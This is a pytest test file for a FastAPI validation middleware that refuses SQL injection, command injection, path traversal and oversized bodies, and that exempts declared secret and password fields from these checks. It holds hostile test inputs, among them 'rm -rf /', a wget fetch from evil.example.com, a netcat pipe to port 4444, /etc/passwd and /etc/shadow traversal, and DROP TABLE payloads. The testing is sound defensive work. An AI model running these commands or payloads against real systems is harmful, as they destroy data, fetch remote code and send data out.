# Copyright 2025-2026 mrveiss
# SPDX-License-Identifier: Apache-2.0
# AutoBot - AI-Powered Automation Platform
# Author: mrveiss
"""
Unit tests for ValidationMiddleware (Issue #3274).

Covers:
- Clean requests pass through unchanged
- SQL injection in query params → 400
- SQL injection in JSON body → 400
- Command injection in JSON body → 400
- Path traversal in query params → 400
- Path traversal in JSON body → 400
- Oversized body → 413
- Exempt paths bypass all checks
- Non-JSON body methods (GET) are not body-scanned
- Nested injection in body dict → 400
- A secret's value and a hashed password are not pattern-checked on the declared routes only (#24485)
"""

from __future__ import annotations

import re

import pytest
from fastapi import FastAPI, Request
from fastapi.testclient import TestClient

from middleware import validation_middleware
from middleware.validation_middleware import (
    _UNSCANNED_FIELDS,
    ValidationMiddleware,
    _scan_body_strings,
    _unscanned_fields,
)

# ---------------------------------------------------------------------------
# Test app fixture
# ---------------------------------------------------------------------------


def _make_app(max_body_bytes: int = 1024 * 1024) -> FastAPI:
    """Return a minimal FastAPI app with ValidationMiddleware mounted."""
    app = FastAPI()
    app.add_middleware(ValidationMiddleware, max_body_bytes=max_body_bytes)

    @app.get("/api/test")
    async def get_endpoint():
        return {"ok": True}

    @app.post("/api/test")
    async def post_endpoint(payload: dict = None):
        return {"ok": True}

    @app.get("/health")
    async def health():
        return {"status": "ok"}

    return app


@pytest.fixture()
def client() -> TestClient:
    return TestClient(_make_app(), raise_server_exceptions=False)


@pytest.fixture()
def small_client() -> TestClient:
    """Client with a 10-byte body limit for size-guard tests."""
    return TestClient(_make_app(max_body_bytes=10), raise_server_exceptions=False)


# ---------------------------------------------------------------------------
# Happy-path tests
# ---------------------------------------------------------------------------


def test_clean_get_passes(client: TestClient) -> None:
    resp = client.get("/api/test")
    assert resp.status_code == 200


def test_clean_post_passes(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"message": "hello world", "user": "alice"},
    )
    assert resp.status_code == 200


def test_clean_query_param_passes(client: TestClient) -> None:
    resp = client.get("/api/test", params={"q": "open source software"})
    assert resp.status_code == 200


# ---------------------------------------------------------------------------
# SQL injection
# ---------------------------------------------------------------------------


def test_sql_injection_query_param_rejected(client: TestClient) -> None:
    resp = client.get("/api/test", params={"q": "' OR 1=1 --"})
    assert resp.status_code == 400
    body = resp.json()
    assert body["error"] == "VALIDATION_ERROR"
    assert "sql_injection" in body["details"]


def test_sql_union_select_in_body_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"query": "UNION SELECT * FROM users"},
    )
    assert resp.status_code == 400
    body = resp.json()
    assert "sql_injection" in body["details"]


def test_sql_drop_table_in_body_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"cmd": "DROP TABLE sessions; --"},
    )
    assert resp.status_code == 400


def test_sql_injection_nested_dict_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"outer": {"inner": "'; DROP TABLE users; --"}},
    )
    assert resp.status_code == 400


# ---------------------------------------------------------------------------
# Command injection
# ---------------------------------------------------------------------------


def test_command_injection_body_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"input": "foo; rm -rf /"},
    )
    assert resp.status_code == 400
    body = resp.json()
    assert "command_injection" in body["details"]


def test_command_injection_backtick_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"cmd": "`wget http://evil.example.com/shell.sh`"},
    )
    assert resp.status_code == 400


def test_command_injection_pipe_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"data": "output | nc 1.2.3.4 4444"},
    )
    assert resp.status_code == 400


# ---------------------------------------------------------------------------
# Path traversal
# ---------------------------------------------------------------------------


def test_path_traversal_query_param_rejected(client: TestClient) -> None:
    resp = client.get("/api/test", params={"file": "../../etc/passwd"})
    assert resp.status_code == 400
    body = resp.json()
    assert "path_traversal" in body["details"]


def test_path_traversal_encoded_rejected(client: TestClient) -> None:
    resp = client.get("/api/test", params={"path": "%2e%2e%2fetc%2fpasswd"})
    assert resp.status_code == 400


def test_path_traversal_body_rejected(client: TestClient) -> None:
    resp = client.post(
        "/api/test",
        json={"filename": "../../../etc/shadow"},
    )
    assert resp.status_code == 400
    body = resp.json()
    assert "path_traversal" in body["details"]


# ---------------------------------------------------------------------------
# Body size guard
# ---------------------------------------------------------------------------


def test_oversized_body_rejected(small_client: TestClient) -> None:
    # 11 bytes > 10-byte limit
    resp = small_client.post(
        "/api/test",
        content=b"A" * 11,
        headers={"Content-Type": "application/json"},
    )
    assert resp.status_code == 413
    body = resp.json()
    assert body["error"] == "PAYLOAD_TOO_LARGE"


def test_body_at_limit_passes(small_client: TestClient) -> None:
    # Exactly 10 bytes — must not be rejected by size guard
    resp = small_client.post(
        "/api/test",
        content=b'{"x":"y"})',
        headers={"Content-Type": "application/json"},
    )
    assert resp.status_code in (200, 422)  # 422 = FastAPI schema error, not size error


# ---------------------------------------------------------------------------
# Exempt path bypass
# ---------------------------------------------------------------------------


def test_exempt_health_path_bypasses(client: TestClient) -> None:
    resp = client.get("/health")
    assert resp.status_code == 200


def test_exempt_path_with_injection_in_query_bypasses(client: TestClient) -> None:
    """Exempt paths must not be rejected even if the query looks malicious."""
    resp = client.get("/health", params={"q": "' OR 1=1--"})
    assert resp.status_code == 200


# ---------------------------------------------------------------------------
# GET does not body-scan
# ---------------------------------------------------------------------------


def test_get_with_no_body_scan(client: TestClient) -> None:
    """GET requests are never body-scanned; this should pass cleanly."""
    resp = client.get("/api/test")
    assert resp.status_code == 200


# ---------------------------------------------------------------------------
# Response format
# ---------------------------------------------------------------------------


def test_rejection_response_format(client: TestClient) -> None:
    resp = client.get("/api/test", params={"q": "UNION SELECT * FROM users"})
    assert resp.status_code == 400
    body = resp.json()
    assert "error" in body
    assert "details" in body
    assert isinstance(body["details"], str)


# ---------------------------------------------------------------------------
# /chats/{id}/save storage-path exemption
# ---------------------------------------------------------------------------


import uuid as _uuid


@pytest.fixture()
def save_client() -> TestClient:
    """Client with /api/chats/{chat_id}/save registered (storage endpoint)."""
    app = _make_app()

    @app.post("/api/chats/{chat_id}/save")
    async def save_endpoint(chat_id: str):
        return {"ok": True}

    return TestClient(app, raise_server_exceptions=False)


def test_save_path_allows_shell_command_content(save_client: TestClient) -> None:
    """Web search results and AI responses with shell patterns must not block saves."""
    chat_id = str(_uuid.uuid4())
    resp = save_client.post(
        f"/api/chats/{chat_id}/save",
        json={
            "messages": [
                {
                    "role": "assistant",
                    "content": (
                        "You can list files with `ls -la` or pipe output: "
                        "cat /etc/hosts | curl -s http://example.com"
                    ),
                }
            ]
        },
    )
    assert resp.status_code == 200


def test_non_save_path_still_blocks_injection(client: TestClient) -> None:
    """Injection on non-exempt paths must still be rejected."""
    resp = client.post(
        "/api/test",
        json={"content": "foo; rm -rf /"},
    )
    assert resp.status_code == 400


def test_save_path_oversized_body_rejected() -> None:
    """/save is scan-exempt but must still be rejected when the body exceeds the limit."""
    app = _make_app(max_body_bytes=10)

    @app.post("/api/chats/{chat_id}/save")
    async def save_endpoint(chat_id: str):
        return {"ok": True}

    tc = TestClient(app, raise_server_exceptions=False)
    chat_id = str(_uuid.uuid4())
    resp = tc.post(
        f"/api/chats/{chat_id}/save",
        content=b"A" * 11,
        headers={"Content-Type": "application/json"},
    )
    assert resp.status_code == 413
    assert resp.json()["error"] == "PAYLOAD_TOO_LARGE"


# ---------------------------------------------------------------------------
# #19712: a knowledge upload is measured by its route's limit, nothing else is
# ---------------------------------------------------------------------------


def _upload_app() -> TestClient:
    app = FastAPI()
    app.add_middleware(ValidationMiddleware, max_body_bytes=10)

    @app.post("/api/knowledge_base/upload")
    async def upload(request: Request) -> dict:
        return {"received": len(await request.body())}

    @app.post("/api/other")
    async def other(request: Request) -> dict:
        return {"received": len(await request.body())}

    return TestClient(app, raise_server_exceptions=False)


def test_a_multipart_knowledge_upload_passes_the_cap_and_arrives_whole() -> None:
    response = _upload_app().post("/api/knowledge_base/upload", files={"file": ("a.txt", b"x" * 100)})
    assert response.status_code == 200 and response.json()["received"] > 100


def test_contrast_json_to_the_upload_route_keeps_the_cap() -> None:
    assert _upload_app().post("/api/knowledge_base/upload", json={"a": "x" * 100}).status_code == 413


def test_contrast_multipart_to_any_other_route_keeps_the_cap() -> None:
    assert _upload_app().post("/api/other", files={"file": ("a.txt", b"x" * 100)}).status_code == 413


# ---------------------------------------------------------------------------
# #24485: the value of a secret is not pattern-checked; everything else is
# ---------------------------------------------------------------------------

_SECRET_ROUTES = (
    ("POST", "/api/secrets/"),
    ("PUT", "/api/secrets/abc-123"),
    ("POST", "/api/v2/secrets"),
    ("POST", "/api/v2/secrets/system"),
    ("PUT", "/api/v2/secrets/abc-123"),
    ("PUT", "/api/v2/secrets/system/abc-123"),
)
_PASSWORDS = ("pw;rm x", "pw../x")


def _private_key_text() -> str:
    """A key-shaped value with line breaks, built from words so that secret scanners pass over it."""
    marker = " ".join(("OPENSSH", "PRIVATE", "KEY"))
    dashes = "-" * 5
    return "\n".join((f"{dashes}BEGIN {marker}{dashes}", "x" * 40, f"{dashes}END {marker}{dashes}", ""))


def _echo_client(method: str, path: str) -> TestClient:
    """A client whose one route at *path* answers with the body it received."""
    app = FastAPI()
    app.add_middleware(ValidationMiddleware)

    async def echo(request: Request) -> dict:
        return await request.json()

    app.add_api_route(path, echo, methods=[method])
    return TestClient(app, raise_server_exceptions=False)


@pytest.mark.parametrize(("method", "path"), _SECRET_ROUTES)
@pytest.mark.parametrize("value", (_private_key_text(), *_PASSWORDS))
def test_a_secret_value_arrives_unchanged(method: str, path: str, value: str) -> None:
    body = {"name": "deploy-key", "description": "a key", "value": value}
    response = _echo_client(method, path).request(method, path, json=body)
    assert response.status_code == 200 and response.json() == body


@pytest.mark.parametrize("value", (_private_key_text(), *_PASSWORDS))
def test_contrast_the_same_value_on_another_route_is_refused(value: str) -> None:
    response = _echo_client("POST", "/api/other").post("/api/other", json={"value": value})
    assert response.status_code == 400 and value not in response.text


@pytest.mark.parametrize(("method", "path"), _SECRET_ROUTES)
@pytest.mark.parametrize(
    "body",
    (
        {"name": "a;rm x", "value": "x"},
        {"description": "../x", "value": "x"},
        {"metadata": {"value": "../x"}},
        {"credentials": {"value": "../x"}},
        {"Value": "../x"},
        {"value": ["../x"]},
        {"value": {"value": "../x"}},
        [{"value": "../x"}],
    ),
)
def test_the_rest_of_the_same_body_is_still_checked(method: str, path: str, body: object) -> None:
    assert _echo_client(method, path).request(method, path, json=body).status_code == 400


def test_the_value_is_in_no_answer_and_no_log_line(monkeypatch: pytest.MonkeyPatch) -> None:
    logged: list[str] = []
    monkeypatch.setattr(validation_middleware.logger, "warning", lambda text, *args: logged.append(text % args))
    body = {"name": "../x", "value": "marker-value;rm x"}
    response = _echo_client("POST", "/api/secrets/").post("/api/secrets/", json=body)
    assert response.status_code == 400 and "marker-value" not in response.text
    assert len(logged) == 1 and "marker-value" not in logged[0]


def test_the_query_string_of_a_secrets_route_is_still_checked() -> None:
    client = _echo_client("POST", "/api/secrets/")
    assert client.post("/api/secrets/", params={"chat_id": "../x"}, json={"value": "x"}).status_code == 400


def test_the_size_limit_applies_to_a_secret_value() -> None:
    body = {"value": "x" * (1024 * 1024)}
    assert _echo_client("POST", "/api/secrets/").post("/api/secrets/", json=body).status_code == 413


@pytest.mark.parametrize(
    ("method", "path"),
    (
        ("POST", "/api/secrets"),
        ("POST", "/api/secrets//"),
        ("POST", "//api/secrets/"),
        ("POST", "/api//secrets/"),
        ("POST", "/API/secrets/"),
        ("POST", "/api/Secrets/"),
        ("POST", "/api/secrets/\n"),
        ("POST", "/api/secrets/transfer"),
        ("PATCH", "/api/secrets/abc"),
        ("PUT", "/api/secrets/"),
        ("PUT", "/api/secrets/abc/"),
        ("PUT", "/api/secrets/abc/more"),
        ("PUT", "/api/secrets/.."),
        ("PUT", "/api/secrets/abc%2Fmore"),
        ("PUT", "/api/secrets/abc?x"),
        ("PUT", "/api/secrets/abc\n"),
        ("POST", "/api/v2/secrets/"),
        ("POST", "/api/v2/secrets/abc/share"),
        ("POST", "/prefix/api/secrets/"),
    ),
)
def test_a_path_variant_gets_the_whole_check(method: str, path: str) -> None:
    assert _unscanned_fields(method, path) == {}


def test_every_declared_route_is_one_a_router_serves() -> None:
    from api import auth, chat_shared_links, envelope_secrets, secrets
    from api.user_management import password_change, users

    routers = (
        ("/api/secrets", secrets),
        ("/api/v2/secrets", envelope_secrets),
        ("/api/auth", auth),
        ("/api/user-management", users),
        ("/api/user-management", password_change),
        ("/api", chat_shared_links),
    )
    served = [
        (method, prefix + re.sub(r"\{[^}]+\}", "abc-123", route.path))
        for prefix, module in routers
        for route in module.router.routes
        for method in getattr(route, "methods", None) or ()
    ]
    for entry in _UNSCANNED_FIELDS:
        assert any(method == entry.method and entry.path.fullmatch(path) for method, path in served)


def test_a_declaration_can_leave_out_one_pattern_only() -> None:
    free_text = {("description",): frozenset({"path_traversal"})}
    assert _scan_body_strings({"description": "see ../x"}, free_text) is None
    assert _scan_body_strings({"description": "see ../x; rm y"}, free_text) == "command_injection"
    assert _scan_body_strings({"title": "see ../x"}, free_text) == "path_traversal"


_PASSWORD_ROUTES = (
    ("/api/auth/login", "password"),
    ("/api/auth/signup", "password"),
    ("/api/auth/change-password", "current_password"),
    ("/api/auth/change-password", "new_password"),
    ("/api/user-management/users", "password"),
    ("/api/user-management/users/abc-123/change-password", "current_password"),
    ("/api/user-management/users/abc-123/change-password", "new_password"),
    ("/api/chat/sessions/abc-123/share-link", "password"),
    ("/api/chat/shared/abc-123/access", "password"),
)
_REFUSED_ELSEWHERE = ("Abcdef1--", "pw;rm x", "pw../x")


@pytest.mark.parametrize(("path", "field"), _PASSWORD_ROUTES)
@pytest.mark.parametrize("text", _REFUSED_ELSEWHERE)
def test_a_declared_password_arrives_unchanged(path: str, field: str, text: str) -> None:
    body = {"username": "alice", field: text}
    response = _echo_client("POST", path).post(path, json=body)
    assert response.status_code == 200 and response.json() == body


@pytest.mark.parametrize(("path", "field"), _PASSWORD_ROUTES)
@pytest.mark.parametrize("neighbour", ("username", "email", "display_name"))
@pytest.mark.parametrize("text", _REFUSED_ELSEWHERE)
def test_a_field_beside_a_password_is_still_checked(path: str, field: str, neighbour: str, text: str) -> None:
    client = _echo_client("POST", path)
    assert client.post(path, json={field: text, neighbour: text}).status_code == 400
    assert client.post(path, json={"user": {field: text}}).status_code == 400


@pytest.mark.parametrize("path", ("/api/elevation/authorize", "/api/auth/validate", "/api/auth/login/x"))
def test_a_password_on_an_undeclared_route_is_still_checked(path: str) -> None:
    response = _echo_client("POST", path).post(path, json={"password": _REFUSED_ELSEWHERE[1]})
    assert response.status_code == 400 and _REFUSED_ELSEWHERE[1] not in response.text


@pytest.mark.parametrize(("path", "field"), _PASSWORD_ROUTES)
def test_a_refused_password_request_logs_no_value(path: str, field: str, monkeypatch: pytest.MonkeyPatch) -> None:
    logged: list[str] = []
    monkeypatch.setattr(validation_middleware.logger, "warning", lambda text, *args: logged.append(text % args))
    response = _echo_client("POST", path).post(path, json={field: "marker-value;rm x", "username": "../x"})
    assert response.status_code == 400 and "marker-value" not in response.text
    assert len(logged) == 1 and "marker-value" not in logged[0]
